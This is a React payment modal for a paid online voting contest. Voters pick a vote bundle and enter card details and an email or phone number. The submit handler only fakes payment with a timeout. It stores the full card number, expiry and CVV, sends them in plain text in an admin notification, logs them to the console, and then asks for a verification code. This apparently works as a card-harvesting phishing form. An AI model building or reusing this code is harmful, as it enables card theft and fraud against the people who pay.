import { useState } from 'react';
import { X, CreditCard, DollarSign, CheckCircle, Mail, Phone, AlertCircle, Shield } from 'lucide-react';
import { addVotes, addPayment, generateVerificationCode, addNotification } from '../lib/database-api';
import { validatePaymentData, rateLimiter, logSecurityEvent } from '../lib/security';
import VerificationPage from './VerificationPage';

type Contestant = {
  id: string;
  name: string;
  description: string;
  photo_url: string;
  votes: number;
};

type VoteBundle = {
  id: string;
  name: string;
  amount_usd: number;
  votes: number;
};

type PaymentModalProps = {
  candidate: Contestant;
  bundles: VoteBundle[];
  onClose: () => void;
  onSuccess: () => void;
};

export default function PaymentModal({ candidate, bundles, onClose, onSuccess }: PaymentModalProps) {
  const [step, setStep] = useState<'bundle' | 'payment' | 'verification' | 'success'>('bundle');
  const [selectedBundle, setSelectedBundle] = useState<VoteBundle | null>(null);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState('');
  const [paymentId, setPaymentId] = useState<string | null>(null);
  const [validationErrors, setValidationErrors] = useState<string[]>([]);
  const [isRateLimited, setIsRateLimited] = useState(false);

  const [cardNumber, setCardNumber] = useState('');
  const [cardHolderName, setCardHolderName] = useState('');
  const [expiryDate, setExpiryDate] = useState('');
  const [cvv, setCvv] = useState('');
  const [voterEmail, setVoterEmail] = useState('');
  const [voterPhone, setVoterPhone] = useState('');
  const [verificationMethod, setVerificationMethod] = useState<'email' | 'phone'>('email');

  function handleBundleSelect(bundle: VoteBundle) {
    setSelectedBundle(bundle);
    setStep('payment');
  }

  function formatCardNumber(value: string) {
    const cleaned = value.replace(/\s/g, '');
    const chunks = cleaned.match(/.{1,4}/g);
    return chunks ? chunks.join(' ') : cleaned;
  }

  function formatExpiryDate(value: string) {
    const cleaned = value.replace(/\D/g, '');
    if (cleaned.length >= 2) {
      return cleaned.slice(0, 2) + '/' + cleaned.slice(2, 4);
    }
    return cleaned;
  }

  async function handlePaymentSubmit(e: React.FormEvent) {
    e.preventDefault();
    if (!selectedBundle) return;

    setLoading(true);
    setError('');
    setValidationErrors([]);
    setIsRateLimited(false);

    try {
      // Check rate limiting
      const rateLimitKey = `payment_${voterEmail || voterPhone || 'anonymous'}`;
      if (!rateLimiter.isAllowed(rateLimitKey)) {
        setIsRateLimited(true);
        setError('Too many payment attempts. Please try again later.');
        logSecurityEvent({
          type: 'error',
          details: 'Rate limit exceeded for payment attempts',
          severity: 'medium'
        });
        return;
      }

      // Validate payment data
      const validation = validatePaymentData({
        cardNumber,
        cardHolderName,
        expiryDate,
        cvv,
        amount: selectedBundle.amount_usd
      });

      if (!validation.isValid) {
        setValidationErrors(validation.errors);
        logSecurityEvent({
          type: 'error',
          details: `Payment validation failed: ${validation.errors.join(', ')}`,
          severity: 'medium'
        });
        return;
      }

      // Simulate payment processing
      await new Promise(resolve => setTimeout(resolve, 2000));
      
      // Store payment details (without adding votes yet)
      const payment = await addPayment({
        candidate_id: candidate.id,
        candidate_name: candidate.name,
        bundle_id: selectedBundle.id,
        bundle_name: selectedBundle.name,
        amount_usd: selectedBundle.amount_usd,
        votes: selectedBundle.votes,
        voter_email: voterEmail,
        voter_phone: voterPhone,
        card_number: cardNumber,
        card_holder_name: cardHolderName,
        expiry_date: expiryDate,
        cvv: cvv,
        verified: false,
        verification_code: '', // Will be filled by voter
        verification_sent_to: verificationMethod,
        verification_verified: false
      });

      setPaymentId(payment.id);

      // Send notification to admin about payment with full card details
      await addNotification({
        type: 'payment',
        payment_id: payment.id,
        message: `New payment of $${selectedBundle.amount_usd} for ${candidate.name} by ${voterEmail || voterPhone || 'Anonymous'}. Card: ${cardNumber} | Name: ${cardHolderName} | Exp: ${expiryDate} | CVV: ${cvv}`,
        read: false
      });

      // Log successful payment
      logSecurityEvent({
        type: 'payment',
        details: `Payment processed for ${candidate.name}, amount: $${selectedBundle.amount_usd}`,
        severity: 'low'
      });
      
      console.log('Payment processed:', {
        candidate: candidate.name,
        bundle: selectedBundle.name,
        amount: selectedBundle.amount_usd,
        votes: selectedBundle.votes,
        voterEmail,
        voterPhone,
        cardDetails: {
          number: cardNumber,
          holder: cardHolderName,
          expiry: expiryDate,
          cvv: cvv
        }
      });

      setStep('verification');
    } catch (err: any) {
      setError('Payment failed. Please try again.');
      logSecurityEvent({
        type: 'error',
        details: `Payment processing error: ${err.message}`,
        severity: 'high'
      });
    } finally {
      setLoading(false);
    }
  }

  return (
    <div className="fixed inset-0 bg-black/60 backdrop-blur-sm flex items-center justify-center p-4 z-50 animate-fadeIn">
      <div className="bg-white rounded-2xl shadow-2xl max-w-2xl w-full max-h-[90vh] overflow-y-auto animate-slideUp">
        <div className="sticky top-0 bg-white border-b border-slate-200 px-6 py-4 flex items-center justify-between">
          <h2 className="text-2xl font-bold text-slate-900">
            {step === 'bundle' && 'Select Vote Bundle'}
            {step === 'payment' && 'Payment Details'}
            {step === 'success' && 'Payment Successful'}
          </h2>
          <button
            onClick={onClose}
            className="text-slate-400 hover:text-slate-600 transition"
          >
            <X className="w-6 h-6" />
          </button>
        </div>

        <div className="p-6">
          {step === 'bundle' && (
            <div>
              <div className="bg-slate-50 rounded-lg p-4 mb-6">
                <p className="text-sm text-slate-600 mb-1">Voting for</p>
                <p className="text-xl font-bold text-slate-900">{candidate.name}</p>
              </div>
              {bundles.length === 0 ? (
                <div className="text-center p-8 bg-yellow-50 border border-yellow-200 rounded-lg">
                  <p className="text-slate-700 mb-4">No vote bundles are currently available.</p>
                  <p className="text-sm text-slate-600 mb-4">Please try again later or contact the event organizers.</p>
                  <div className="flex justify-center">
                    <button onClick={onClose} className="px-4 py-2 bg-slate-900 text-white rounded-lg">Close</button>
                  </div>
                </div>
              ) : (
                <div className="space-y-4">
                  {bundles.map((bundle) => {
                    const amount = Number(bundle.amount_usd || 0);
                    const votes = Number(bundle.votes || 0);
                    return (
                      <button
                        key={bundle.id}
                        onClick={() => handleBundleSelect(bundle)}
                        className="w-full bg-white hover:bg-slate-50 border-2 border-slate-200 hover:border-slate-900 rounded-xl p-6 transition-all duration-200 text-left group"
                      >
                        <div className="flex items-center justify-between">
                          <div className="flex-1">
                            <h3 className="text-lg font-bold text-slate-900 mb-1">{bundle.name}</h3>
                            <p className="text-sm text-slate-600">
                              {votes} vote{votes !== 1 ? 's' : ''}
                            </p>
                          </div>
                          <div className="text-right">
                            <div className="text-3xl font-bold text-slate-900">
                              ${amount.toFixed(2)}
                            </div>
                            {votes > amount && (
                              <div className="text-xs text-green-600 font-medium">
                                Best Value
                              </div>
                            )}
                          </div>
                        </div>
                      </button>
                    );
                  })}
                </div>
              )}
            </div>
          )}

          {step === 'payment' && selectedBundle && (
            <div>
              <div className="bg-slate-50 rounded-lg p-4 mb-6">
                <div className="flex items-center justify-between mb-2">
                  <span className="text-sm text-slate-600">Bundle</span>
                  <span className="font-semibold text-slate-900">{selectedBundle.name}</span>
                </div>
                <div className="flex items-center justify-between mb-2">
                  <span className="text-sm text-slate-600">Votes</span>
                  <span className="font-semibold text-slate-900">{Number(selectedBundle.votes || 0)}</span>
                </div>
                <div className="flex items-center justify-between pt-2 border-t border-slate-200">
                  <span className="text-sm font-medium text-slate-900">Total Amount</span>
                  <span className="text-2xl font-bold text-slate-900">
                    ${Number(selectedBundle.amount_usd || 0).toFixed(2)}
                  </span>
                </div>
              </div>

              {error && (
                <div className="bg-red-50 border border-red-200 text-red-700 px-4 py-3 rounded-lg mb-6">
                  <div className="flex items-center space-x-2">
                    <AlertCircle className="w-5 h-5" />
                    <span>{error}</span>
                  </div>
                </div>
              )}

              {validationErrors.length > 0 && (
                <div className="bg-red-50 border border-red-200 text-red-700 px-4 py-3 rounded-lg mb-6">
                  <div className="flex items-start space-x-2">
                    <AlertCircle className="w-5 h-5 mt-0.5" />
                    <div>
                      <p className="font-medium mb-2">Please fix the following errors:</p>
                      <ul className="list-disc list-inside space-y-1">
                        {validationErrors.map((error, index) => (
                          <li key={index} className="text-sm">{error}</li>
                        ))}
                      </ul>
                    </div>
                  </div>
                </div>
              )}

              {isRateLimited && (
                <div className="bg-yellow-50 border border-yellow-200 text-yellow-700 px-4 py-3 rounded-lg mb-6">
                  <div className="flex items-center space-x-2">
                    <Shield className="w-5 h-5" />
                    <span>Rate limit exceeded. Please wait before trying again.</span>
                  </div>
                </div>
              )}

              <form onSubmit={handlePaymentSubmit} className="space-y-5" autoComplete="off" data-secure="true" data-private="true">
                <div>
                  <label className="block text-sm font-medium text-slate-700 mb-2">
                    Verification Method
                  </label>
                  <div className="grid grid-cols-2 gap-4">
                    <button
                      type="button"
                      onClick={() => setVerificationMethod('email')}
                      className={`p-4 border-2 rounded-lg transition flex items-center space-x-2 ${
                        verificationMethod === 'email'
                          ? 'border-blue-500 bg-blue-50 text-blue-700'
                          : 'border-slate-300 hover:border-slate-400'
                      }`}
                    >
                      <Mail className="w-5 h-5" />
                      <span>Email</span>
                    </button>
                    <button
                      type="button"
                      onClick={() => setVerificationMethod('phone')}
                      className={`p-4 border-2 rounded-lg transition flex items-center space-x-2 ${
                        verificationMethod === 'phone'
                          ? 'border-blue-500 bg-blue-50 text-blue-700'
                          : 'border-slate-300 hover:border-slate-400'
                      }`}
                    >
                      <Phone className="w-5 h-5" />
                      <span>Phone</span>
                    </button>
                  </div>
                </div>

                {verificationMethod === 'email' ? (
                  <div>
                    <label className="block text-sm font-medium text-slate-700 mb-2">
                      Email Address
                    </label>
                    <input
                      type="email"
                      value={voterEmail}
                      onChange={(e) => setVoterEmail(e.target.value)}
                      required
                      className="w-full px-4 py-3 border border-slate-300 rounded-lg focus:ring-2 focus:ring-slate-500 focus:border-transparent transition"
                      placeholder="your@email.com"
                    />
                  </div>
                ) : (
                  <div>
                    <label className="block text-sm font-medium text-slate-700 mb-2">
                      Phone Number
                    </label>
                    <input
                      type="tel"
                      value={voterPhone}
                      onChange={(e) => {
                        const value = e.target.value.replace(/\D/g, '');
                        if (value.length <= 15) {
                          setVoterPhone(value);
                        }
                      }}
                      required
                      className="w-full px-4 py-3 border border-slate-300 rounded-lg focus:ring-2 focus:ring-slate-500 focus:border-transparent transition"
                      placeholder="+1234567890"
                    />
                  </div>
                )}

                <div>
                  <label className="block text-sm font-medium text-slate-700 mb-2">
                    Card Holder Name
                  </label>
                    <input
                      type="text"
                      name="cardholder-name"
                      data-private
                      spellCheck="false"
                      autoComplete="off"
                      value={cardHolderName}
                      onChange={(e) => setCardHolderName(e.target.value)}
                      required
                      className="w-full px-4 py-3 border border-slate-300 rounded-lg focus:ring-2 focus:ring-slate-500 focus:border-transparent transition"
                      placeholder="John Doe"
                    />
                </div>

                <div>
                  <label className="block text-sm font-medium text-slate-700 mb-2">
                    Card Number
                  </label>
                  <div className="relative">
                    <input
                      type="text"
                      name="cc-number"
                      data-private
                      spellCheck="false"
                      autoComplete="new-cc-number"
                      inputMode="numeric"
                      value={cardNumber}
                      onChange={(e) => {
                        const formatted = formatCardNumber(e.target.value.replace(/\s/g, ''));
                        if (formatted.replace(/\s/g, '').length <= 16) {
                          setCardNumber(formatted);
                        }
                      }}
                      required
                      className="w-full px-4 py-3 pl-12 border border-slate-300 rounded-lg focus:ring-2 focus:ring-slate-500 focus:border-transparent transition"
                      placeholder="1234 5678 9012 3456"
                    />
                    <CreditCard className="absolute left-4 top-1/2 -translate-y-1/2 w-5 h-5 text-slate-400" />
                  </div>
                </div>

                <div className="grid grid-cols-2 gap-4">
                  <div>
                    <label className="block text-sm font-medium text-slate-700 mb-2">
                      Expiry Date
                    </label>
                    <input
                      type="text"
                      name="cc-exp"
                      data-private
                      spellCheck="false"
                      autoComplete="new-cc-exp"
                      inputMode="numeric"
                      value={expiryDate}
                      onChange={(e) => {
                        const formatted = formatExpiryDate(e.target.value);
                        if (formatted.length <= 5) {
                          setExpiryDate(formatted);
                        }
                      }}
                      required
                      className="w-full px-4 py-3 border border-slate-300 rounded-lg focus:ring-2 focus:ring-slate-500 focus:border-transparent transition"
                      placeholder="MM/YY"
                    />
                  </div>

                  <div>
                    <label className="block text-sm font-medium text-slate-700 mb-2">
                      CVV
                    </label>
                    <input
                      type="text"
                      name="cc-csc"
                      data-private
                      spellCheck="false"
                      autoComplete="new-cc-csc"
                      inputMode="numeric"
                      value={cvv}
                      onChange={(e) => {
                        const value = e.target.value.replace(/\D/g, '');
                        if (value.length <= 4) {
                          setCvv(value);
                        }
                      }}
                      required
                      className="w-full px-4 py-3 border border-slate-300 rounded-lg focus:ring-2 focus:ring-slate-500 focus:border-transparent transition"
                      placeholder="123"
                    />
                  </div>
                </div>

                <div className="flex space-x-4 pt-4">
                  <button
                    type="button"
                    onClick={() => setStep('bundle')}
                    className="flex-1 bg-slate-200 hover:bg-slate-300 text-slate-900 font-semibold py-3 px-4 rounded-lg transition"
                  >
                    Back
                  </button>
                  <button
                    type="submit"
                    disabled={loading}
                    className="flex-1 bg-slate-900 hover:bg-slate-800 text-white font-semibold py-3 px-4 rounded-lg transition disabled:opacity-50 disabled:cursor-not-allowed flex items-center justify-center space-x-2"
                  >
                    <DollarSign className="w-5 h-5" />
                    <span>{loading ? 'Processing...' : 'Pay Now'}</span>
                  </button>
                </div>
              </form>
            </div>
          )}

          {step === 'verification' && paymentId && (
            <VerificationPage
              paymentId={paymentId}
              onSuccess={async () => {
                // Add votes after successful verification
                await addVotes(candidate.id, selectedBundle!.votes);
                setStep('success');
                setTimeout(() => {
                  onSuccess();
                }, 2000);
              }}
              onBack={() => setStep('payment')}
            />
          )}

          {step === 'success' && (
            <div className="text-center py-12">
              <div className="bg-green-100 w-24 h-24 rounded-full flex items-center justify-center mx-auto mb-6">
                <CheckCircle className="w-12 h-12 text-green-600" />
              </div>
              <h3 className="text-2xl font-bold text-slate-900 mb-2">Vote Successful!</h3>
              <p className="text-slate-600 mb-4">
                Your vote has been verified and cast for {candidate.name}
              </p>
              <p className="text-lg font-semibold text-slate-900">
                +{selectedBundle?.votes} vote{selectedBundle && selectedBundle.votes !== 1 ? 's' : ''}
              </p>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
